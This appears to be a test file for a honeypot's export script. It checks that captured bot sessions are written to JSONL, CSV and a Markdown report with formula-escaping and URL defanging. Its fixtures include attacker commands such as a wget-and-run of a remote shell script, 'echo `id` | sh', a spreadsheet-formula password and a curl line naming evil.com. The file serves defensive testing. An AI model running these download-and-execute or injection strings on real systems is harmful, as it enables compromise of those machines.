"""scripts/export_data.py against moto: sessions built by ingest -> data/ files."""

import csv
import json
import sys
from datetime import datetime, timezone

import common
import ingest
from conftest import ROOT

sys.path.insert(0, str(ROOT / "scripts"))
import export_data  # noqa: E402

from test_pipeline import ATTACK, SCANNER, cowrie, header  # noqa: E402


def test_export_writes_jsonl_csv_and_report(aws, monkeypatch, tmp_path):
    monkeypatch.setattr(ingest.geoip, "lookup", lambda ip: {"country": "Germany", "country_code": "DE", "city": "Berlin"})
    monkeypatch.delenv("SUMMARIZER_FUNCTION")  # don't invoke the summarizer
    injection = [  # a bot whose password and command would be spreadsheet formulas
        cowrie("cowrie.session.connect", "ccc333", 0, src_ip="198.51.100.66", dst_port=23, protocol="telnet"),
        cowrie("cowrie.login.success", "ccc333", 1, src_ip="198.51.100.66", username="admin", password="=1+1"),
        cowrie("cowrie.command.input", "ccc333", 2, src_ip="198.51.100.66", input="echo `id` | sh"),
        cowrie("cowrie.session.closed", "ccc333", 3, src_ip="198.51.100.66", duration=3.0),
    ]
    ingest.process_batch([header()] + ATTACK + SCANNER + injection)
    common.table().update_item(
        Key={"pk": "SESSION#aaa111", "sk": "METADATA"},
        UpdateExpression="SET summary_status = :d, summary = :s",
        ExpressionAttributeValues={":d": "done", ":s": "Fetched <b>x.sh</b> from http://203.0.113.9/x.sh and ran it."},
    )

    sessions = export_data.load_sessions("botpot-test", "us-east-1")
    assert [s["session_id"] for s in sessions] == ["aaa111", "bbb222", "ccc333"]
    kept = [s for s in sessions if s["src_ip"] != "198.51.100.66"]
    export_data.export(kept, tmp_path, "botpot-test", excluded_ip_count=1,
                       exported_at=datetime(2026, 12, 8, tzinfo=timezone.utc))

    rows = [json.loads(line) for line in (tmp_path / "sessions.jsonl").read_text().splitlines()]
    attack = rows[0]
    assert len(rows) == 2 and "pk" not in attack and "gsi1sk" not in attack
    assert attack["country"] == "Germany" and attack["password"] == "admin123" and attack["duration"] == 9.2
    assert attack["summary"].startswith("Fetched") and attack["downloads"][0]["url"] == "http://203.0.113.9/x.sh"
    assert [e["kind"] for e in attack["events"]][:3] == ["connect", "client_version", "login_failed"]
    connect = attack["events"][0]
    assert connect["dst_port"] == 2222 and "src_ip" not in connect and "dst_ip" not in connect

    with open(tmp_path / "sessions.csv", encoding="utf-8", newline="") as f:
        table = list(csv.DictReader(f))
    assert table[0]["commands"] == "uname -a\ncd /tmp; wget http://203.0.113.9/x.sh; sh x.sh"
    assert table[0]["files"] == "http://203.0.113.9/x.sh sha256:" + "ab" * 32

    report = (tmp_path / "README.md").read_text(encoding="utf-8")
    assert "2 sessions from 1 IP addresses in 1 countries" in report
    assert "198.51.100.66" not in report and "Sessions from 1 IP address(es)" in report
    assert "hxxp://203.0.113.9/x.sh" in report and "&lt;b>" in report  # summary defanged, no HTML
    assert f"https://www.virustotal.com/gui/file/{'ab' * 32}" in report
    assert "### 1. 1 session from 1 IP address" in report


def test_csv_and_markdown_escaping(tmp_path):
    session = {"session_id": "x", "start_time": "2026-12-08T00:00:00.000000Z", "password": "=1+1", "events": []}
    export_data.write_csv(tmp_path / "s.csv", [session])
    with open(tmp_path / "s.csv", encoding="utf-8", newline="") as f:
        assert next(csv.DictReader(f))["password"] == "'=1+1"

    assert export_data.code("a|b") == "` a\\|b `"
    assert export_data.code("echo `id`") == "`` echo `id` ``"
    assert export_data.code("") == "*(empty)*"
    assert export_data.prose("see `curl http://a/b` and <sip:x@y> at www.evil.com") == \
        "see `curl hxxp://a/b` and &lt;sip:x@y> at www[.]evil.com"
    assert export_data.defang("the password www.") == "the password www."
    assert export_data.code_block(["echo ```"]).startswith("````sh\n")
